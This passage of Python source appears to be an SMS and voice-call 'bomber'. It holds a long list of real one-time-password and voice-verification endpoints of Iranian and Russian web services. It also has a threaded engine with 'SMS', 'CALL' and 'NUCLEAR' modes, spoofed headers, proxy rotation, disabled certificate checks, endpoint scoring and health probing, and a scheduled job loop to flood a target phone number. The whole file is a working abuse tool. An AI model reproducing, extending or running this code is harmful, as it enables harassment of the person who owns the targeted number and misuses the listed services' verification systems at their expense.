("Rubika","https://messengerg2c4.iranlms.ir/","POST","json",{"api_version":"3","method":"sendCode","data":{"phone_number":"{phone}","send_type":"SMS"}},False),
("Bama","https://bama.ir/signin-checkforcellnumber","POST","form_str","cellNumber={phone_zero}",False),
("Bitpin","https://api.bitpin.ir/v1/usr/sub_phone/","POST","json",{"phone":"{phone_zero}"},False),
("Achareh","https://api.achareh.co/v2/accounts/login/","POST","json",{"phone":"98{phone}"},False),
("Zigap","https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp","POST","json",{"phoneNumber":"{phone_full}"},False),
("Mootanroo","https://api.mootanroo.com/api/v3/auth/send-otp","POST","json",{"PhoneNumber":"{phone_zero}"},False),
("Tebinja","https://www.tebinja.com/api/v1/users","POST","json",{"username":"{phone_zero}"},False),
("Dosma","https://app.dosma.ir/api/v1/account/send-otp/","POST","json",{"mobile":"{phone_zero}"},False),
("Wisgoon","https://gateway.wisgoon.com/api/v1/auth/login/","POST","json",{"phone":"{phone_zero}"},False),
("See5","https://crm.see5.net/api_ajax/sendotp.php","POST","form",{"mobile":"{phone_zero}","action":"sendsms"},False),
("DrSaina","https://www.drsaina.com/RegisterLogin","POST","form_str","PhoneNumber={phone_zero}",False),
("Ghasedak24","https://ghasedak24.com/user/ajax_register","POST","form",{"username":"{phone_zero}"},False),
("Iranicard","https://api.iranicard.ir/api/v1/register","POST","form",{"mobile":"{phone_zero}"},False),
("Mashinbank","https://mashinbank.com/api2/users/check","POST","form",{"mobileNumber":"{phone_zero}"},False),
("Cinematicket","https://cinematicket.org/api/v1/users/signup","POST","json",{"phone_number":"{phone_zero}"},False),
("Melix","https://melix.shop/site/api/v1/user/otp","POST","json",{"mobile":"{phone_zero}"},False),
("Dastakht","https://dastkhat-isad.ir/api/v1/user/store","POST","json",{"mobile":"{phone}","countryCode":98,"device_os":2},False),
("Sibbank","https://api.sibbank.ir/v1/auth/login","POST","json",{"phone_number":"{phone_zero}"},False),
("Topnoor","https://backend.topnoor.ir/web/v1/user/otp","POST","json",{"mobile":"{phone_zero}"},False),
("Alinance","https://api.alinance.com/user/register/mobile/send/","POST","json",{"phone_number":"{phone_zero}"},False),
("Ehteraman","https://api.ehteraman.com/api/request/otp","POST","json",{"mobile":"{phone_zero}"},False),
("Hamrahbours","https://api.hbbs.ir/authentication/SendCode","POST","json",{"MobileNumber":"{phone_zero}"},False),
("Homtick","https://auth.homtick.com/api/V1/User/GetVerifyCode","POST","json",{"mobileOrEmail":"{phone_zero}"},False),
("Iranamlaak","https://api.iranamlaak.net/authenticate/send/otp/to/mobile/via/sms","POST","json",{"AgencyMobile":"{phone_zero}"},False),
("Karchidari","https://api.kcd.app/api/v1/auth/login","POST","json",{"mobile":"{phone_zero}"},False),
("Paymishe","https://api.paymishe.com/api/v1/otp/registerOrLogin","POST","json",{"mobile":"{phone_zero}"},False),
("Podro","https://api.pod.ir/api/v1/otp/registerOrLogin","POST","json",{"mobile":"{phone_zero}"},False),
("Rayshomar","https://api.rayshomar.ir/api/Register/RegistrMobile","POST","form_str","MobileNumber={phone_zero}",False),
("Bitex24","https://bitex24.com/api/v1/auth/sendSms?mobile={phone_zero}&dial_code=0","GET","none",{},False),
("Offch","https://api.offch.com/auth/otp","POST","json",{"username":"{phone_zero}"},False),
("iGame","https://igame.ir/api/play/otp/send","POST","json",{"phone":"{phone_zero}"},False),
("KavirMotor","https://kavirmotor.com/sms/send","POST","json",{"phoneNumber":"{phone_zero}"},False),
("Badparak","https://badparak.com/register/request_verification_code","POST","json",{"mobile":"{phone_zero}"},False),
("Bartarinha","https://bartarinha.com/Advertisement/Users/RequestLoginMobile","POST","form",{"mobileNo":"{phone_zero}"},False),
("Hiss","https://hiss.ir/wp-admin/admin-ajax.php","POST","form",{"phone_email":"{phone_zero}","action":"bakala_send_code"},False),
("Paaakar","https://api.paaakar.com/v1/customer/register-login?version=new1","POST","json",{"mobile":"{phone_zero}"},False),
("AtrinElec","https://www.atrinelec.com/ajax/SendSmsVerfiyCode","POST","form",{"mobile":"{phone_zero}"},False),
("Dastaneman","https://dastaneman.com/User/SendCode","POST","form",{"mobile":"0098{phone}"},False),
("HovalVakil","https://api.hovalvakil.com/api/User/SendConfirmCode?userName={phone}","GET","none",{},False),
("DigiGhate","https://api.digighate.com/v2/public/code?phone={phone}","GET","none",{},False),
("Ketab.ir","https://sso-service.ketab.ir/api/v2/signup/otp?Mobile={phone_zero}&OtpSmsType=1","GET","none",{},False),
("SnappShop","https://apix.snappshop.co/auth/v1/pre-login","POST","json",{"mobile":"{phone_zero}"},False),
("PashikShoes","https://api.pashikshoes.com/v1/customer/register-login","POST","json",{"mobile":"{phone_zero}"},False),
("Fafait","https://api2.fafait.net/oauth/check-user","POST","json",{"id":"{phone_zero}"},False),
("Telewebion","https://gateway.telewebion.com/shenaseh/api/v2/auth/step-one","POST","json",{"code":"98","phone":"{phone}","smsStatus":"default"},False),
("Caropex","https://caropex.com/api/v1/user/login","POST","json",{"mobile":"{phone_zero}"},False),
("Dalfak","https://www.dalfak.com/api/auth/sendVerificationCode","POST","json",{"type":1,"value":"{phone_zero}"},False),
("ParkBag","https://parkbag.com/fa/Account/RegisterOrLoginByMobileNumber","POST","form",{"MobaileNumber":"{phone}"},False),
("TelKetab","https://telketab.com/opt_field/check_secret","POST","form",{"identity":"{phone_zero}"},False),
("Mahouney","https://mahouney.com/fa/Account/RegisterOrLoginByMobileNumber","POST","form",{"MobaileNumber":"{phone_zero}"},False),
("Meidane","https://meidane.com/accounts/login","POST","form",{"mobile":"{phone}"},False),
("TechSiro","https://techsiro.com/send-otp","POST","json",{"mobile":"{phone_zero}"},False),
("NovinParse","https://novinparse.com/Page/PageAction.aspx","POST","form",{"Action":"SendVerifyCode","mobile":"{phone_zero}"},False),
("TitoMarket","https://titomarket.com/index.php?route=account/login_verify/verify","POST","form",{"telephone":"{phone_zero}"},False),
("Eaccount","https://eaccount.ir/api/v1/sessions/login_request","POST","json",{"mobile_phone":"{phone_zero}"},False),
("MyDigiPay","https://app.mydigipay.com/digipay/api/users/send-sms","POST","json",{"cellNumber":"{phone_zero}"},False),
("FoodCenter","https://www.foodcenter.ir/account/sabtmobile","POST","form_str","mobile={phone_zero}",False),
("MoboGift","https://mobogift.com/signin","POST","json",{"username":"{phone_zero}"},False),
("IranTic","https://www.irantic.com/api/login/request","POST","json",{"mobile":"{phone_zero}"},False),
("Dadhesab","https://api.dadhesab.ir/user/entry","POST","json",{"username":"{phone_zero}"},False),
("RefahTea","https://refahtea.ir/wp-admin/admin-ajax.php","POST","form",{"mobile":"{phone_zero}"},False),
("MamiFood","https://mamifood.org/Registration.aspx/SendValidationCode","POST","json",{"Phone":"{phone}"},False),
("WatchOnline","https://api.watchonline.shop/api/v1/otp/request","POST","json",{"mobile":"{phone_zero}"},False),
("Digify","https://apollo.digify.shop/graphql","POST","json",{"operationName":"Mutation","variables":{"content":{"phone_number":"{phone_zero}"}},"query":"mutation Mutation($content: MerchantRegisterOTPSendContent) { merchantRegister { otpSend(content: $content) __typename } }"},False),
("VK","https://api.vk.com/method/auth.sendCode","POST","form",{"phone":"{phone_full}","v":"5.199"},False),
("OK","https://ok.ru/api/auth/sendCode","POST","json",{"phone":"{phone_full}"},False),
("Yandex","https://passport.yandex.com/api/registration/sms","POST","json",{"phone":"{phone_full}"},False),
("Wildberries","https://auth.wildberries.ru/api/v2/auth/send-code","POST","json",{"phone":"{phone_full}"},False),
("Avito","https://www.avito.ru/api/auth/phone","POST","json",{"phone":"{phone_full}"},False),
("MailRu","https://account.mail.ru/api/v1/auth/send_code","POST","json",{"phone":"{phone_full}"},False),
("Rutube","https://rutube.ru/api/auth/send_code","POST","json",{"phone":"{phone_full}"},False),
("Lamoda","https://www.lamoda.ru/api/v1/auth/send-code","POST","json",{"phone":"{phone_full}"},False),
("AliExpressRU","https://login.aliexpress.ru/api/phone/code","POST","json",{"phone":"{phone_full}"},False),
("Drom","https://auto.drom.ru/api/auth/sms","POST","json",{"phone":"{phone_full}"},False),
("Snapp(Call)","https://app.snapp.taxi/api/api-passenger-oauth/v2/otp/call","POST","json",{"cellphone":"{phone_full}"},True),
("SnappV2(Call)","https://app.snapp.taxi/api/api-passenger-oauth/v3/call-otp","POST","json",{"cellphone":"{phone}"},True),
("Tap30(Call)","https://tap33.me/api/v2/user/call","POST","json",{"credential":{"phoneNumber":"{phone_zero}","role":"PASSENGER"},"method":"voice"},True),
("Tapsi(Call)","https://api.tapsi.ir/api/v2.2/user/voice","POST","json",{"phoneNumber":"{phone_zero}","role":"PASSENGER"},True),
("TapsiDrv(Call)","https://api.tapsi.ir/api/v2.2/user/voice/driver","POST","json",{"phoneNumber":"{phone_zero}","role":"DRIVER"},True),
("Divar(Call)","https://api.divar.ir/v5/auth/call-otp","POST","json",{"phone":"{phone}"},True),
("SnappFood(Call)","https://snappfood.ir/mobile/v2/user/call-otp","POST","json",{"cellphone":"{phone_zero}"},True),
("Alibaba(Call)","https://ws.alibaba.ir/api/v3/account/mobile/call-otp","POST","json",{"phoneNumber":"{phone_zero}"},True),
("Gap(Call)","https://core.gap.im/v1/user/resendCode.json","GET","params",{"mobile":"{phone_full}","type":"IVR"},True),
("GapFilm(Call)","https://core.gapfilm.ir/api/v3.1/Account/CallLogin","POST","json",{"Username":"{phone}","Type":3},True),
("Sheypoor(Call)","https://www.sheypoor.com/api/v10.0.0/auth/call","POST","form",{"username":"{phone_zero}"},True),
("Azki(Call)","https://www.azki.com/api/vehicleorder/api/customer/register/login-with-vocal-verification-code","GET","params",{"phoneNumber":"{phone_zero}"},True),
("Bimito(Call)","https://bimito.com/api/core/app/user/send-voice-otp","POST","json",{"phoneNumber":"{phone_zero}"},True),
("DrDr(Call)","https://drdr.ir/api/registerEnrollment/sendVoiceCode","POST","params",{"phoneNumber":"{phone_full}","userType":"PATIENT"},True),
("MrBilit(Call)","https://auth.mrbilit.com/api/Token/send/byCall","GET","params",{"mobile":"{phone_zero}"},True),
("MrBilitV2(Call)","https://auth.mrbilit.com/api/v2/Token/sendVoice","POST","json",{"mobile":"{phone_zero}","source":2},True),
("NovinBook(Call)","https://novinbook.com/index.php","POST","form",{"route":"account/phone","phone":"{phone_zero}","call":"yes"},True),
("Paklean(Call)","https://client.api.paklean.com/user/resendVoiceCode","POST","json",{"username":"{phone_zero}"},True),
("Ragham(Call)","https://web.raghamapp.com/api/users/code/voice","POST","json",{"phone":"{phone_full}"},True),
("Trip(Call)","https://gateway.trip.ir/api/Totp/voice","POST","json",{"PhoneNumber":"{phone_zero}"},True),
("Achareh(Call)","https://api.achareh.co/v2/accounts/login/voice","POST","json",{"phone":"98{phone}"},True),
("Zigap(Call)","https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp/voice","POST","json",{"phoneNumber":"{phone_full}"},True),
("Mootanroo(Call)","https://api.mootanroo.com/api/v3/auth/send-voice-otp","POST","json",{"PhoneNumber":"{phone_zero}"},True),
("Tebinja(Call)","https://www.tebinja.com/api/v1/users/voice-otp","POST","json",{"username":"{phone_zero}"},True),
("Dosma(Call)","https://app.dosma.ir/api/v1/account/send-voice-otp","POST","json",{"mobile":"{phone_zero}"},True),
("Wisgoon(Call)","https://gateway.wisgoon.com/api/v1/auth/voice-login","POST","json",{"phone":"{phone_zero}"},True),
("Tagmond(Call)","https://tagmond.com/call_verification","POST","form_str","phone_number={phone_zero}",True),
("Didnegar(Call)","https://www.didnegar.com/wp-admin/admin-ajax.php","POST","form_str","action=digits_check_mob&mobileNo={phone}&digits_otp_method=voice",True),
("DrSaina(Call)","https://www.drsaina.com/RegisterLogin/Call","POST","form_str","PhoneNumber={phone_zero}&callType=voice",True),
("Limome(Call)","https://my.limoome.com/api/auth/login/voice-otp","POST","form",{"mobileNumber":"{phone}","country":"1","type":"voice"},True),
("Ghasedak24(Call)","https://ghasedak24.com/user/ajax_voice_register","POST","form",{"username":"{phone_zero}"},True),
("Iranicard(Call)","https://api.iranicard.ir/api/v1/register/voice","POST","form",{"mobile":"{phone_zero}"},True),
("Mashinbank(Call)","https://mashinbank.com/api2/users/voice-check","POST","form",{"mobileNumber":"{phone_zero}"},True),
("Cinematicket(Call)","https://cinematicket.org/api/v1/users/signup/voice","POST","json",{"phone_number":"{phone_zero}"},True),
("Melix(Call)","https://melix.shop/site/api/v1/user/otp/voice","POST","json",{"mobile":"{phone_zero}"},True),
("Dastakht(Call)","https://dastkhat-isad.ir/api/v1/user/voice-store","POST","json",{"mobile":"{phone}","countryCode":98,"device_os":2},True),
("Sibbank(Call)","https://api.sibbank.ir/v1/auth/login/voice","POST","json",{"phone_number":"{phone_zero}"},True),
("Topnoor(Call)","https://backend.topnoor.ir/web/v1/user/otp/voice","POST","json",{"mobile":"{phone_zero}"},True),
("Alinance(Call)","https://api.alinance.com/user/register/mobile/send/voice","POST","json",{"phone_number":"{phone_zero}"},True),
("Ehteraman(Call)","https://api.ehteraman.com/api/request/voice-otp","POST","json",{"mobile":"{phone_zero}"},True),
("Hamrahbours(Call)","https://api.hbbs.ir/authentication/SendVoiceCode","POST","json",{"MobileNumber":"{phone_zero}"},True),
("Homtick(Call)","https://auth.homtick.com/api/V1/User/GetVoiceVerifyCode","POST","json",{"mobileOrEmail":"{phone_zero}"},True),
("Iranamlaak(Call)","https://api.iranamlaak.net/authenticate/send/voice/otp","POST","json",{"AgencyMobile":"{phone_zero}"},True),
("Karchidari(Call)","https://api.kcd.app/api/v1/auth/login/voice","POST","json",{"mobile":"{phone_zero}"},True),
("Paymishe(Call)","https://api.paymishe.com/api/v1/otp/voice-register","POST","json",{"mobile":"{phone_zero}"},True),
("Podro(Call)","https://api.pod.ir/api/v1/otp/voice-register","POST","json",{"mobile":"{phone_zero}"},True),
("Rayshomar(Call)","https://api.rayshomar.ir/api/Register/RegistrMobileVoice","POST","form_str","MobileNumber={phone_zero}",True),
("Offch(Call)","https://api.offch.com/auth/voice-otp","POST","json",{"username":"{phone_zero}"},True),
("iGame(Call)","https://igame.ir/api/play/voice-otp/send","POST","json",{"phone":"{phone_zero}"},True),
("KavirMotor(Call)","https://kavirmotor.com/voice/send","POST","json",{"phoneNumber":"{phone_zero}"},True),
("Badparak(Call)","https://badparak.com/register/request_voice_verification","POST","json",{"mobile":"{phone_zero}"},True),
("Bartarinha(Call)","https://bartarinha.com/Advertisement/Users/RequestVoiceLogin","POST","form",{"mobileNo":"{phone_zero}"},True),
("Hiss(Call)","https://hiss.ir/wp-admin/admin-ajax.php","POST","form",{"phone_email":"{phone_zero}","action":"bakala_send_voice_code"},True),
("Paaakar(Call)","https://api.paaakar.com/v1/customer/voice-register","POST","json",{"mobile":"{phone_zero}"},True),
("AtrinElec(Call)","https://www.atrinelec.com/ajax/SendVoiceVerfiyCode","POST","form",{"mobile":"{phone_zero}"},True),
("Dastaneman(Call)","https://dastaneman.com/User/SendVoiceCode","POST","form",{"mobile":"0098{phone}"},True),
("HovalVakil(Call)","https://api.hovalvakil.com/api/User/SendVoiceConfirmCode?userName={phone}","GET","none",{},True),
("DigiGhate(Call)","https://api.digighate.com/v2/public/voice-code?phone={phone}","GET","none",{},True),
("Ketab.ir(Call)","https://sso-service.ketab.ir/api/v2/signup/voice-otp?Mobile={phone_zero}&OtpSmsType=2","GET","none",{},True),
("SnappShop(Call)","https://apix.snappshop.co/auth/v1/pre-login/voice","POST","json",{"mobile":"{phone_zero}"},True),
("PashikShoes(Call)","https://api.pashikshoes.com/v1/customer/voice-register","POST","json",{"mobile":"{phone_zero}"},True),
("Fafait(Call)","https://api2.fafait.net/oauth/voice-check","POST","json",{"id":"{phone_zero}"},True),
("Telewebion(Call)","https://gateway.telewebion.com/shenaseh/api/v2/auth/voice-step","POST","json",{"code":"98","phone":"{phone}","callStatus":"default"},True),
("Caropex(Call)","https://caropex.com/api/v1/user/voice-login","POST","json",{"mobile":"{phone_zero}"},True),
("Dalfak(Call)","https://www.dalfak.com/api/auth/sendVoiceVerification","POST","json",{"type":1,"value":"{phone_zero}"},True),
("ParkBag(Call)","https://parkbag.com/fa/Account/RegisterOrLoginByVoice","POST","form",{"MobaileNumber":"{phone}"},True),
("TelKetab(Call)","https://telketab.com/opt_field/check_voice_secret","POST","form",{"identity":"{phone_zero}"},True),
("Mahouney(Call)","https://mahouney.com/fa/Account/VoiceRegister","POST","form",{"MobaileNumber":"{phone_zero}"},True),
("Meidane(Call)","https://meidane.com/accounts/voice-login","POST","form",{"mobile":"{phone}"},True),
("TechSiro(Call)","https://techsiro.com/send-voice-otp","POST","json",{"mobile":"{phone_zero}"},True),
("NovinParse(Call)","https://novinparse.com/Page/PageAction.aspx","POST","form",{"Action":"SendVoiceVerifyCode","mobile":"{phone_zero}"},True),
("TitoMarket(Call)","https://titomarket.com/index.php","POST","form",{"route":"account/login_verify/voice_verify","telephone":"{phone_zero}"},True),
("Eaccount(Call)","https://eaccount.ir/api/v1/sessions/voice_login","POST","json",{"mobile_phone":"{phone_zero}"},True),
("MyDigiPay(Call)","https://app.mydigipay.com/digipay/api/users/send-voice","POST","json",{"cellNumber":"{phone_zero}"},True),
("MoboGift(Call)","https://mobogift.com/voice-signin","POST","json",{"username":"{phone_zero}"},True),
("IranTic(Call)","https://www.irantic.com/api/login/voice-request","POST","json",{"mobile":"{phone_zero}"},True),
("Dadhesab(Call)","https://api.dadhesab.ir/user/voice-entry","POST","json",{"username":"{phone_zero}"},True),
("RefahTea(Call)","https://refahtea.ir/wp-admin/admin-ajax.php","POST","form",{"mobile":"{phone_zero}","action":"send_voice_otp"},True),
("MamiFood(Call)","https://mamifood.org/Registration.aspx/SendVoiceValidation","POST","json",{"Phone":"{phone}"},True),
("WatchOnline(Call)","https://api.watchonline.shop/api/v1/voice-otp/request","POST","json",{"mobile":"{phone_zero}"},True),
("Digify(Call)","https://apollo.digify.shop/graphql","POST","json",{"operationName":"Mutation","variables":{"content":{"phone_number":"{phone_zero}","type":"voice"}},"query":"mutation { merchantRegister { voiceOtpSend(content: $content) } }"},True),
]

_VAR_HOSTS = ("api.", "ws.", "core.", "app.", "gw.", "platform.")


def _build():
    pool, seen = [], set()
    for n, u, m, k, b, c in RAW:
        a = _mk(n, u, m, k, b, c)
        if a["key"] in seen:
            continue
        seen.add(a["key"])
        pool.append(a)
    if API_VARIANTS > 1:
        for a in list(pool):
            host = urlsplit(a["url"]).hostname or ""
            if not host.startswith(_VAR_HOSTS):
                continue
            for _ in range(API_VARIANTS - 1):
                c = dict(a)
                c["url"] = a["url"].replace(host, f"api.{host}", 1)
                c["key"] = f"{c['method']}:{zlib.crc32(c['url'].encode()):08x}"
                if c["key"] in seen:
                    continue
                seen.add(c["key"])
                pool.append(c)
    random.shuffle(pool)
    return pool


ALL_APIS = _build()
SMS_APIS = [a for a in ALL_APIS if not a["call"]]
CALL_APIS = [a for a in ALL_APIS if a["call"]]
log.info("pool: %s (%s sms / %s call)", len(ALL_APIS), len(SMS_APIS), len(CALL_APIS))


class Scheduler:
    REBUILD = 2.5
    EPS = 0.12

    def __init__(self, apis):
        h = store.scores()
        self._s = {a["key"]: h.get(a["key"], (0, 0.0))[0] for a in apis}
        self._e = {a["key"]: h.get(a["key"], (0, 0.0))[1] for a in apis}
        self._l = threading.Lock()
        self._o = list(apis)
        self._i = 0
        self._t = 0.0
        self._dead = set()

    def next(self):
        with self._l:
            now = time.monotonic()
            if now - self._t >= self.REBUILD:
                self._t = now
                live = [a for a in self._o if a["key"] not in self._dead]
                if len(live) >= 3:
                    self._o = live
                if random.random() < self.EPS:
                    random.shuffle(self._o)
                else:
                    self._o.sort(key=lambda a: -(self._s[a["key"]] * 0.35 + self._e[a["key"]] * 120))
                self._i = 0
            if not self._o:
                return None
            a = self._o[self._i % len(self._o)]
            self._i += 1
            return a

    def hit(self, api, res):
        with self._l:
            k = api["key"]
            cur = self._s[k]
            if res == OK:
                self._s[k] = min(60, cur + 3)
                self._e[k] = self._e[k] * 0.85 + 0.15
            elif res == FAILED:
                self._s[k] = max(-50, cur - 2)
                self._e[k] = self._e[k] * 0.85
                if self._s[k] <= -12:
                    self._dead.add(k)
            else:
                self._e[k] = self._e[k] * 0.9

    def snap(self):
        with self._l:
            return dict(self._s)

    def ema(self):
        with self._l:
            return dict(self._e)


class Bucket:
    def __init__(self, rate):
        self.rate = rate
        self.cap = max(rate, 1.0)
        self._t = self.cap
        self._ts = time.monotonic()
        self._l = threading.Lock()

    def take(self):
        with self._l:
            now = time.monotonic()
            self._t = min(self.cap, self._t + (now - self._ts) * self.rate)
            self._ts = now
            if self._t >= 1.0:
                self._t -= 1.0
                return
            d = (1.0 - self._t) / self.rate
        time.sleep(min(d, 0.2))


class Engine:
    def __init__(self, target, mode="SMS", level="weak", uid=0, duration=None, amount=None):
        self.target = normalize_phone(target)
        self.p = self.target[1:] if self.target.startswith("0") else self.target
        self.pz = self.target
        self.full = "+98" + self.p
        self.mode = mode.upper() if mode in MODES else "SMS"
        self.level = level if level in LEVELS else "weak"
        self.uid = uid
        self.duration = duration
        self.amount = amount
        cfg = LEVELS[self.level]
        self.threads = max(1, min(cfg["threads"], cfg["cap"], MAX_THREADS))
        self.bucket = Bucket(cfg["rate"]) if cfg["rate"] else None
        self._stop = threading.Event()
        self.finished = threading.Event()
        self._l = threading.Lock()
        self.sent = self.failed = self.limited = self.calls = self.total = 0
        self._ok_ts = time.monotonic()
        self.abort_reason = ""
        self.phase = "idle"
        self.last_names = deque(maxlen=30)

    @property
    def stopped(self):
        return self._stop.is_set()

    def stop(self, reason=""):
        if reason:
            self.abort_reason = reason
        self._stop.set()

    def _pool(self):
        if self.mode == "CALL":
            return CALL_APIS
        if self.mode == "NUCLEAR":
            return ALL_APIS
        return SMS_APIS

    def _r(self, v):
        if isinstance(v, dict):
            return {k: self._r(x) for k, x in v.items()}
        if isinstance(v, list):
            return [self._r(x) for x in v]
        if isinstance(v, str):
            return (v.replace("{phone_number_zero}", self.pz).replace("{phone_zero}", self.pz)
                    .replace("{phone_number_full}", self.full).replace("{phone_full}", self.full)
                    .replace("{phone_number}", self.p).replace("{phone}", self.p)
                    .replace("{t}", self.pz).replace("{intl}", self.full))
        return v

    def _send(self, api, url, kw, session):
        if api["method"] == "GET":
            return session.get(url, **kw)
        if api["kind"] == "json":
            return session.post(url, json=self._r(api["body"]), **kw)
        if api["kind"] in ("form", "form_str"):
            return session.post(url, data=self._r(api["body"]), **kw)
        return session.post(url, **kw)

    def _fire(self, api, session, retry=True):
        url = self._r(api["url"])
        kw = {"headers": spoof_headers(), "timeout": (REQUEST_TIMEOUT, REQUEST_TIMEOUT),
              "verify": False}
        if api["params"]:
            kw["params"] = self._r(api["params"])
        px = next_proxy()
        if px:
            kw["proxies"] = px
        self.last_names.append(api["name"])
        try:
            try:
                resp = self._send(api, url, kw, session)
            except requests.RequestException:
                if "proxies" not in kw:
                    raise
                kw.pop("proxies")
                resp = self._send(api, url, kw, session)
            if resp.status_code == 429 and retry:
                try:
                    wait_s = float(resp.headers.get("Retry-After", 1) or 1)
                except ValueError:
                    wait_s = 1.0
                time.sleep(min(wait_s, 1.5))
                return self._fire(api, session, retry=False)
            try:
                body = resp.content[:8192].lower()
            except Exception:
                body = b""
            res = classify(resp.status_code, body)
            if LOG_REQUESTS:
                log.debug("%s %s │ %s │ %s", api["method"], url, resp.status_code, res)
            return res
        except requests.RequestException as e:
            if LOG_REQUESTS:
                log.debug("%s %s │ exc │ %s", api["method"], url, e)
            return FAILED

    def _bump(self, res, is_call):
        with self._l:
            self.total += 1
            if res == OK:
                self.sent += 1
                if is_call:
                    self.calls += 1
            elif res == LIMITED:
                self.limited += 1
            else:
                self.failed += 1

    def _worker(self, sched, session):
        while not self._stop.is_set():
            if self.amount and self.sent >= self.amount:
                self._stop.set()
                break
            api = sched.next()
            if api is None:
                break
            if self.bucket:
                self.bucket.take()
            try:
                res = self._fire(api, session)
            except Exception:
                log.exception("fire")
                res = FAILED
            sched.hit(api, res)
            self._bump(res, api["call"])
            if res == OK:
                self._ok_ts = time.monotonic()

    def pre_probe(self, limit=None):
        apis = self._pool()
        if not apis:
            return set()
        limit = limit or HEALTH_PROBE
        sample = random.sample(apis, min(limit, len(apis)))
        live, scores = set(), []
        lock = threading.Lock()

        def probe(a, s):
            r = self._fire(a, s, retry=False)
            with lock:
                if r == OK:
                    live.add(a["key"])
                    scores.append((a["key"], 50))
                elif r == LIMITED:
                    live.add(a["key"])
                    scores.append((a["key"], 20))
                else:
                    scores.append((a["key"], -40))

        s = _session(32)
        try:
            with ThreadPoolExecutor(max_workers=24) as p:
                list(p.map(lambda a: probe(a, s), sample))
        except Exception:
            log.exception("probe")
        finally:
            s.close()
        try:
            store.set_scores_bulk(scores)
        except sqlite3.Error:
            pass
        return live

    def snap(self, el):
        with self._l:
            s, f, lim, c, t = self.sent, self.failed, self.limited, self.calls, self.total
        cl = s + f
        return {"sent": s, "failed": f, "limited": lim, "calls": c, "attempts": t,
                "accuracy": (s / cl * 100) if cl else 0.0, "elapsed": el,
                "rps": s / max(el, 1.0), "threads": self.threads, "mode": self.mode,
                "level": self.level, "target": self.target,
                "duration": self.duration, "amount": self.amount}

    def run(self, on_progress=None, pre_sort=False):
        base = {"sent": 0, "failed": 0, "limited": 0, "calls": 0, "attempts": 0, "accuracy": 0.0,
                "elapsed": 0, "rps": 0, "threads": self.threads, "mode": self.mode,
                "level": self.level, "target": self.target,
                "duration": self.duration, "amount": self.amount}
        if self.mode != "CALL" and store.blocked(self.target):
            self.finished.set()
            return {**base, "blocked": True}
        apis = self._pool()
        if not apis:
            self.finished.set()
            return base

        if pre_sort:
            self.phase = "probe"
            try:
                live = self.pre_probe()
            except Exception:
                log.exception("pre_probe")
                live = set()
            if live:
                apis.sort(key=lambda a: 0 if a["key"] in live else 1)
        self.phase = "run"

        self._stop.clear()
        self._ok_ts = time.monotonic()
        sched = Scheduler(apis)
        start = time.monotonic()
        deadline = start + self.duration if self.duration else None
        workers = min(self.threads, max(2, len(apis) * 2))

        session = _session(workers + 64)
        threading.Thread(target=self._flush, args=(sched,), daemon=True).start()

        try:
            with ThreadPoolExecutor(max_workers=workers) as pool:
                futs = [pool.submit(self._worker, sched, session) for _ in range(workers)]
                while not self._stop.is_set():
                    time.sleep(0.5)
                    if deadline and time.monotonic() >= deadline:
                        self._stop.set()
                        break
                    if self.total > 60 and time.monotonic() - self._ok_ts > STALL_LIMIT:
                        self.stop("سرویس‌ها پاسخ نمی‌دهند")
                        break
                    if on_progress:
                        try:
                            on_progress(self.snap(time.monotonic() - start))
                        except Exception:
                            log.exception("progress")
                self._stop.set()
                wait(futs, timeout=REQUEST_TIMEOUT + 5)
        except Exception:
            log.exception("run")
        finally:
            self._stop.set()
            try:
                store.save_scores(sched.snap())
                store.save_ema(sched.ema())
            except Exception:
                pass
            try:
                session.close()
            except Exception:
                pass
            self.phase = "done"
            self.finished.set()
        r = self.snap(time.monotonic() - start)
        log.info("done %s %s %s ok=%s lim=%s fail=%s", self.target, self.mode, self.level,
                 r["sent"], r["limited"], r["failed"])
        return r

    def _flush(self, sched):
        while not self._stop.wait(15.0):
            try:
                store.save_scores(sched.snap())
                store.save_ema(sched.ema())
            except sqlite3.Error:
                pass


class Health:
    def __init__(self, number):
        self.target = normalize_phone(number)
        self.engine = Engine(self.target, "NUCLEAR", "special")
        self._stop = threading.Event()
        self.lock = threading.Lock()
        self.ok = self.limited = self.dead = self.done = 0
        self.total = len(ALL_APIS)
        self.rows = []
        self._scores = []

    def stop(self):
        self._stop.set()

    def _probe(self, api, session):
        if self._stop.is_set():
            return
        res = self.engine._fire(api, session, retry=False)
        with self.lock:
            self.done += 1
            if res == OK:
                self.ok += 1
                self._scores.append((api["key"], 50))
            elif res == LIMITED:
                self.limited += 1
                self._scores.append((api["key"], 20))
            else:
                self.dead += 1
                self._scores.append((api["key"], -40))
            self.rows.append((api["name"], res))

    def run(self, on_tick=None):
        session = _session(64)
        try:
            with ThreadPoolExecutor(max_workers=32) as pool:
                futs = [pool.submit(self._probe, a, session) for a in ALL_APIS]
                while True:
                    _, pending = wait(futs, timeout=1.5)
                    if on_tick:
                        try:
                            on_tick(self)
                        except Exception:
                            log.exception("health tick")
                    if not pending or self._stop.is_set():
                        break
        finally:
            try:
                session.close()
            except Exception:
                pass
            try:
                store.set_scores_bulk(self._scores)
                store.set_set("health_ts", int(time.time()))
            except sqlite3.Error:
                pass
        return self


def start_job_loop(handler):
    def loop():
        while True:
            try:
                for job in store.due_jobs():
                    store.job_status(job["id"], "running")
                    try:
                        handler(job)
                    except Exception:
                        log.exception("job %s", job["id"])
                        store.job_status(job["id"], "failed")
            except Exception:
                log.exception("job loop")
            time.sleep(15)

    threading.Thread(target=loop, daemon=True).start()
